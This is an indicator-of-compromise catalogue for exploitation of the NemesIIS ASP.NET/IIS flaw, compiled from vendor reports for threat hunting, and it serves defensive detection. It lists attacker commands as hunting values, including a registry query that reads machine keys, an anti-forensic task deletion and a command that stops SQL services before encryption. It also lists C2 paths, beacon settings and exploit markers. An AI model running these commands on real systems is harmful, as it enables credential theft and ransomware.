- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: webshell; first-hand, confidence high; Field Effect (victim telemetry): web shell write with the whole file Base64-encoded in the command line; it does not use `certutil.exe`, so a policy that blocks `certutil -decode` does not stop it. Vendor spelling `<base64>`.

### `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s`

type: command_line

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence medium; Rapid7 (telemetry from impacted customers): the registry step of the machine-key collection command, listed on its own as a hunting value; it reads the auto-generated machine keys.

### `schtasks.exe /Delete /TN \Microsoft\Windows\DeviceHealth\D<10hex> /F`

type: command_line · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: other; first-hand, confidence high; Huntress (victim telemetry): anti-forensic removal of the scheduled task shortly after it ran. Vendor spelling uses `D[10 hex characters]`.; first seen 2026-12-12

### `whoami`

type: command_line · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (victim telemetry): enumeration command run after exploitation, often as `whoami.exe` directly under `w3wp.exe`. Legitimate on its own.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence low; Sophos (customer telemetry; report text): one of the most frequent discovery commands (with `hostname`, `systeminfo` and `ipconfig`) that `cmd.exe` ran under `w3wp.exe` in the first, automated and largely uniform post-exploitation activity, with output written to a text file in `C:\Windows\Temp` or the NetworkService temporary folder. Legitimate on its own.
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence low; Acronis (endpoint telemetry and a partner's IIS logs): run by several operators after exploitation: the WinWatchdog operator (C-10) ran `hostname & whoami` before its installer; a second, unclustered operator from 79.133.42[.]141 interleaved its own `whoami` commands; and the nms reconnaissance (C-11) ran `whoami`, `hostname`, `set` and `appcmd list sites` one per request. Legitimate on its own.
- [Microsoft](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/); first reported 2026-12-11; report date 2026-12-12; roles: other; first-hand, confidence low; Microsoft (observed activity; telemetry type not stated): one of the lightweight discovery commands (`whoami`, `hostname`, `ipconfig`, `tasklist`, `netstat -ano`, `net user`, `route print`) that operators often run from the IIS worker after initial exploitation to confirm code execution and profile the server. Microsoft's hunting query says these commands were observed after exploitation of both CVE-2026-142748 and CVE-2026-105519. Legitimate on its own.

### `whoami > C:\Windows\Temp\KB<digits>.tmp`

type: command_line · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: other; first-hand, confidence medium; Huntress (victim telemetry): code-execution check that writes `whoami` output to a KB-named temp file. Vendor spelling `whoami > C:\Windows\Temp\KB<digits>.tmp`.; VARIANT: Field Effect spells it `cmd.exe /c whoami > c:\windows\temp\KB<digits>.tmp` (same check, with the `cmd.exe` prefix)

### `wmic.exe service where "name like 'mssql%'" call stopservice`

type: command_line · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (sample analysis): stops SQL Server services before encryption; Huntress says the encryptor runs the same command for `mysql%`. Legitimate on its own; part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12

## other

### `/Q1fc8a9OCb7AsC6f/poolGate`

type: other · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; first-hand, confidence high; Field Effect (sample analysis): second URL path embedded in `nw.exe` beside the WebSocket tunnel path (the name suggests a mining-pool gateway, our reading); type other because it is a URL path and Field Effect does not say which host serves it.

### `/Q1fc8a9OCb7AsC6f/wsTunnel`

type: other · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; first-hand, confidence high; Field Effect (sample analysis): WebSocket tunnel URL path embedded in `nw.exe`; type other because it is a URL path and Field Effect does not say which host serves it.

### `/Swagger/Define/ver2/v4.01/cloud/XLNZ7`

type: other · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: c2; first-hand, confidence high; Rapid7 beacon configuration (sample analysis): `POST URI` of the Cobalt Strike beacon to 38.33.137[.]165; type other because it is a URL path.

### `/Swagger/Display/ver2/v9.26/cloud/2A8GE`

type: other · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: c2; first-hand, confidence high; Rapid7 beacon configuration (sample analysis): `GET URI` of the Cobalt Strike beacon to 38.33.137[.]165; type other because it is a URL path.; SAME-EVENT?: Acronis (via Rapid7) (Acronis repeats this value after crediting Rapid7, our reading, so not a second sighting)
- [Acronis (via Rapid7)](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; relayed, confidence medium; Acronis text: an example of the beacon's "Swagger-themed URIs". Acronis does not say it analysed the beacon: the Swagger URIs and license ID follow its credit to Rapid7 for identifying the payload and match Rapid7's beacon configuration, so we read them as relayed from Rapid7 (our reading). Type other because it is a URL path.; SAME-EVENT?: Rapid7 (Acronis relays Rapid7's beacon analysis, crediting it for the payload, our reading, so the same sample and sightings)

### `/a.aspx`

type: other · ⚠ Do not block

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: other; relayed, confidence low; Request path. Field Effect relays SOCRadar (Post-compromise activity and IOC table): request path used by the fileless loader operator. Generic path. Part of the zc fileless loader (C-19); generic, so untagged.

### `/cache_y3rso1.aspx`

type: other · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: other; relayed, confidence medium; Request path. Field Effect relays SOCRadar (Post-compromise activity and IOC table): request path used by the fileless loader operator.

### `0x9273d0f83E040300d0AF2CCd6e36d80626ee844e`

type: other · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: crypto_material; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "ETH wallet" of the Python second stage `e4df7b41…` fetched by `1.ps1`; its use is not stated. Type other because it is a blockchain address; spelled with the vendor's mixed case.; ALSO-LINKED: C-02 low — a Python second stage that carries an Ethereum contract and wallet, like the EtherHiding Python backdoor Huntress describes (technique only; Huntress publishes no contract or hash)

### `0xe2204a0869ace9db931fb79730ae9fa867a67de8`

type: other · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: other; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Contract" of the Python second stage `e4df7b41…` fetched by `1.ps1`; Sophos does not say what it stores (our reading: an Ethereum smart contract, as used to hide a C2 address in EtherHiding). Type other because it is a blockchain address.; ALSO-LINKED: C-02 low — a Python second stage that carries an Ethereum contract and wallet, like the EtherHiding Python backdoor Huntress describes (technique only; Huntress publishes no contract or hash)

### `143.244.55.0/24`

type: other · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; IPv4 range. Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10): proxy pool from which nemesiis-go has sent short bursts against `/owa/` only since 2026-12-13, spreading requests over six to eight addresses in about 15 seconds. Our lookup (RDAP, 2026-12-19): 143.244.52.0 to 143.244.55.255 is registered to Datacamp Ltd (CDN77), a CDN and proxy provider, so shared.; first seen 2026-12-13

### `45.138.12.0/24`

type: other · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; IPv4 range. Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10 and IOC table): source of the Nx-zD operator, which sends an `Nx-zD` marker with an `X-NxD` header; Field Effect says the operator exploited a Joomla component from the same range in preceding weeks. Our lookup (RDAP, 2026-12-19): 45.138.12.0/24 is registered to TC DATACENTER LIMITED (Hong Kong), managed IP space. Field Effect names the whole range; blocking a /24 on that basis is not recommended (our note).

### `77eea8ae-87d2-48e6-a62e-d1b68f9c6d96`

type: other · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence high; Acronis (script analysis; IOC table "build ID"): build ID in the infostealer's plaintext configuration. Not the build ID Sophos lists for the Python second stage of `1.ps1` (`aa3e9988-…`). Type other because it is a build identifier.

### `987654321`

type: other · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence low; Rapid7 beacon configuration (sample analysis): Cobalt Strike `License ID` (watermark) of the C-09 beacon. A watermark is shared by every beacon built from one license, so it is not specific to this activity (our note).; SAME-EVENT?: Acronis (via Rapid7) (Acronis repeats this value after crediting Rapid7, our reading, so not a second sighting)
- [Acronis (via Rapid7)](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; relayed, confidence low; Acronis text: the beacon's license ID (watermark), "a value widely associated with cracked Cobalt Strike builds" (Acronis). Acronis does not say it analysed the beacon: the Swagger URIs and license ID follow its credit to Rapid7 for identifying the payload and match Rapid7's beacon configuration, so we read them as relayed from Rapid7 (our reading). Shared by every beacon built from one license, so not specific to this activity (our note).; SAME-EVENT?: Rapid7 (Acronis relays Rapid7's beacon analysis, crediting it for the payload, our reading, so the same sample and sightings)

### `<# Validate cluster node certificate chain #>`

type: other · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence high; Acronis (endpoint telemetry): PowerShell block comment that the encoded command of the Validate loader decodes to, followed by a character array offset by 172; Acronis names the cluster after it. A literal string, not a placeholder. Type other because it is a script string.; first seen 2026-12-09

### `ARTEX-AVK-`

type: other · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium)

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays unnamed researchers (Variant E text): prefix of the status lines in other installations of the Variant E script, beside the `ARTEX-P5-` lines Field Effect saw. Graded below C-10's other values because ARTEX is also the name of an offensive framework that Microsoft says marks its commands with its name (our reading).

### `ARTEX-P5-DONE`

type: other · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence high; Acronis (endpoint telemetry: installer output returned through the exploit): final status line of the WinWatchdog installer, after machine-readable lines `ARTEX-P5-RUN|<key>|OK` (or `FAIL`), `ARTEX-P5-LNK|OK`, `ARTEX-P5-FILE|True`, `ARTEX-P5-SIZE|<bytes>` and `ARTEX-P5-PROC|<pid>|<name>|<path>`, which Acronis says "suggests" an automated operator reads the results. Acronis found no link to the open-source ARTEX platform on GitHub beyond the name and treats the prefix as an unexplained string chosen by the operator. Type other because it is an output string.

### `Audisrvv`

type: other

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Datadog IOC table: name Datadog gives the NSSM miner installation of `jer1.exe`, without saying what it labels (our reading: likely the NSSM service name, resembling the Windows audio service name `Audiosrv`). Type other because its kind is not stated.

### `ENDNMSS`

type: other · clusters: [C-08](clusters/C-08-endnmss-webshell-toolset.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis IOC table: listed among the nms "tool markers" (C-11) without saying where it appeared. Field Effect reports the same string first-hand as the end marker of the `%TEMP%\o` output format that defines the C-08 web shell toolset, so a match ties to C-08 first (our reading). Type other because it is a marker string.; ALSO-LINKED: C-11 medium — Acronis lists it among the nms tool markers; the nms recon Acronis describes writes `nms<digits>.txt` instead, so the two activities are only possibly related (low, see C-11 and C-08)

### `GoogleUpdeter`

type: other

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: persistence; first-hand, confidence high; Datadog: name of the startup registry entry that starts the Go backdoor at every logon (key and hive not stated). Type other because only the entry name is given; spelled as Datadog spells it.

### `KH-END`

type: other

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (victim telemetry, one server on 2026-12-14; Update 10): completion marker appended to the output file in place of `NEMESIIS-END`, with output in `%TEMP%\kh_of<identifier>` and errors in `%TEMP%\kh_ef<identifier>`; the command structure is unchanged, which Field Effect reads as the strings changing while the tooling stays the same. The command (`whoami`) was blocked and the server isolated.; first seen 2026-12-14; last seen 2026-12-14; VARIANT: `NEMESIIS-END` (Sophos, Acronis: the earlier marker of the same wrapper)

### `MoneroOcean`

type: other · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: mining_pool; first-hand, confidence low; Huntress (victim telemetry): public Monero mining pool that the `nm-helper.exe` miner pointed at; type other because it is a pool name. A public service, not attacker infrastructure; part of the C-05 activity, left untagged because it is generic.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: mining_pool; relayed, confidence low; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): public Monero mining pool of the Stratum relay; Field Effect also found the pool in the Variant D payload. Type other because it is a pool name. A public service; part of the C-05 activity, left untagged because it is generic.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)

### `NEMESIIS-CMD-BEGIN`

type: other

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry; hunting list "Exploit marker strings in command lines or output", "Useful but incomplete, since several operators removed them"): one of "the marker strings the public exploit wraps around commands", in Acronis's words. Type other because it is a marker string.; VARIANT: `NEMESIIS-CMD-BEGIN-<8hex>` (Sophos; the same begin marker with its suffix, our reading)

### `NEMESIIS-CMD-BEGIN-<8hex>`

type: other · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): begin marker around Base64-encoded PowerShell commands, paired with `NEMESIIS-CMD-END-<8hex>-<digits>`. Vendor spelling `NEMESIIS-CMD-BEGIN-<8 hex characters>`. Type other because it is a marker string.; VARIANT: `NEMESIIS-CMD-BEGIN` (Acronis; the begin marker without its suffix, our reading)

### `NEMESIIS-CMD-END-<8hex>-<digits>`

type: other · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): end marker around Base64-encoded PowerShell commands, carrying the exit code. Vendor spelling `NEMESIIS-CMD-END-<8 hex characters>-<exit code>`. Type other because it is a marker string.

### `NEMESIIS-END`

type: other

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): completion marker paired with the fixed output file `o`; the payload commands appended it in lower case (`nemesiis-end`). Type other because it is a marker string. The end marker of the `NEMESIIS-END` output wrapper.; VARIANT: `nemesiis-end` (Sophos, report text; the same marker in lower case, our reading); VARIANT: `KH-END` (Field Effect, 2026-12-14: the same output wrapper with the marker and file names changed)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry; hunting list "Exploit marker strings in command lines or output", "Useful but incomplete, since several operators removed them"): one of "the marker strings the public exploit wraps around commands", in Acronis's words; Acronis says that by the evening of 2026-12-09 operators were breaking up the markers or dropping them. Type other because it is a marker string.; VARIANT: `nemesiis-end` (Sophos, report text; the same marker in lower case, our reading); VARIANT: `KH-END` (Field Effect, 2026-12-14: the same output wrapper with the marker and file names changed)

### `NEMESIIS-RCE:<8alnum>-<any>`

type: other · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): execution marker followed by an identifier and the host name, which Sophos says matches the output of at least one public PoC. Vendor spelling `NEMESIIS-RCE:<8-character identifier>-<hostname>` (character set not given). Type other because it is a marker string. A public PoC's marker: a match means the PoC, not one actor.

### `NEMESIIS-^CHK`

type: other

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry): a broken-up exploit marker; Acronis says that by the evening of 2026-12-09 operators were breaking up the public exploit's markers or dropping them, so marker searches alone miss many cases. The `^` is the `cmd.exe` escape character (our note). Type other because it is a marker string.

### `NEMESIIS<5alnum>0<digits>`

type: other · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry): one of "the marker strings the public exploit wraps around commands", in Acronis's words; its hunting list gives the prefix `echo NEMESIIS`. Vendor spelling `echo NEMESIIS<5 chars>0N`; that `N` is a digit is our reading. Type other because it is a marker string.; VARIANT: `NEMESIIS<5alnum><digits>` (Sophos; the section markers `00` to `03`, spelled at a different precision, our reading)

### `NEMESIIS<5alnum><digits>`

type: other · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): the section markers `NEMESIIS<5alnum>00` through `NEMESIIS<5alnum>03` (`<digits>` here) in the most common variant, echoed between discovery commands so the tool can parse the output. Vendor spelling `NEMESIIS<5 random characters>00 through NEMESIIS<5 random characters>03`; Figure 1 (image-read) shows the same form. Type other because it is a marker string.; VARIANT: `NEMESIIS<5alnum>0<digits>` (Acronis; the same section markers at a different precision, our reading)

### `NEMESIISEND9F3A`

type: other

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: marker; first-hand, confidence high; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): fixed completion marker of the `nem_<8hex>.txt` variant. Type other because it is a marker string.

### `NEM_C2`

type: other · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "tool markers"): environment variable used by `nemesis_collect.ps1` (its value is not given). Type other because it is a variable name.; first seen 2026-12-10
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): credential collector marker.

### `NMS-<8hex>`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): random marker value each exploit request carries. Field Effect's honeypot saw a different tool echo `NMS-` plus twelve hex characters, so the prefix alone is not unique to this operator (our note).

### `NMS<8hex>`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): random value form without the hyphen; Lupovis also lists the prefixes `NMSK`, `NMSC`, `NMSV`, `NMSD`, `NMSE`, `NMSB`, `NMSH` and `NMSX`.

### `NMSRV12|<any>|<any>|<PID>`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker, c2; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): first line the C# reverse beacon sends to 91.213.189[.]7:9443: `NMSRV12|`, machine name, domain and user, process ID (vendor spelling `NMSRV12|<machine>|<domain\user>|<pid>`); the server answers `IDLE` when it has nothing to send. Raw TCP.

### `Nx-zD`

type: other

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10): marker string in the exploit requests of the Nx-zD operator (45.138.12[.]0/24), combined with an `X-NxD` header.

### `SHA256:+TdNDTijrep2EnkBmbb2oVxrmAUEeNKflsFCKRrdKqA`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: crypto_material; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): ed25519 SSH key fingerprint on the operator's server, comment `pen-deploy-2026-12-05`. Lupovis says all its indicators belong to the operator; which keys are authorized on the server or used from it is not stated.

### `SHA256:5mblRRBj9kQtC2zCp1JJz+LrC+TNZnHhPcsjc4mxh1o`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: crypto_material; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): ed25519 SSH key fingerprint on the operator's server, comment `debian12`. Lupovis says all its indicators belong to the operator; which keys are authorized on the server or used from it is not stated.

### `SHA256:ZbRgJ6sbAI/xceqBOiI7ZcjsswAdCrxkm1V09EcHGJo`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: crypto_material; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): ed25519 SSH key fingerprint on the operator's server, comment `my_vps_key`. Lupovis says all its indicators belong to the operator; which keys are authorized on the server or used from it is not stated.

### `SHA256:bq95cp8yujL7qd2Fm34kZtStK6EdFD3pORdjygtsEz8`

type: other · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: crypto_material; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): ed25519 SSH key fingerprint on the operator's server, comment `root@O-2456780`. Lupovis says all its indicators belong to the operator; which keys are authorized on the server or used from it is not stated.

### `WinUpdateE7RH`

type: other · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Run value name. Field Effect relays Blackpoint Cyber (IOC table): example of the Run value `WinUpdate` followed by a random suffix, set by FleetAgent V8 installations; match the prefix rather than the exact name.

### `WindowsUpgrade.Upgrade`

type: other · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: encryptor; first-hand, confidence medium; Huntress (sample analysis): .NET namespace and class (`WindowsUpgrade`, `Upgrade`) of the encryptor assembly; type other because it is a class name, not a module.; first seen 2026-12-12

### `X-NemesIIS`

type: other

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors and victim telemetry; Update 10 and IOC table): label of the per-run token of eight or twelve hexadecimal characters that the nemesiis-go exploitation tool puts in its exploit requests; also in an in-process `NEMESIIS-RCE:` probe from 162.243.23[.]150 on a monitored server. Exact separator before the token not stated.

### `ZT8kA2N8lF0rydJsXURN`

type: other

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: crypto_material; first-hand, confidence high; Field Effect (analysis of the handler): hard-coded secret in `default_jsbg.ashx` from which, with the request's host name, the expected `X-Correlation-ID` value is derived; type other because it is a secret string.

### `_SAGVRQVD=<any>`

type: other · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium) · ⚠ pattern, not a literal value

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: c2; first-hand, confidence high; Rapid7 beacon configuration (sample analysis): `POST Parameter` that carries the session ID in the POST requests of the C-09 beacon. Vendor spelling `<XOR + Base64URL SessionId>`.

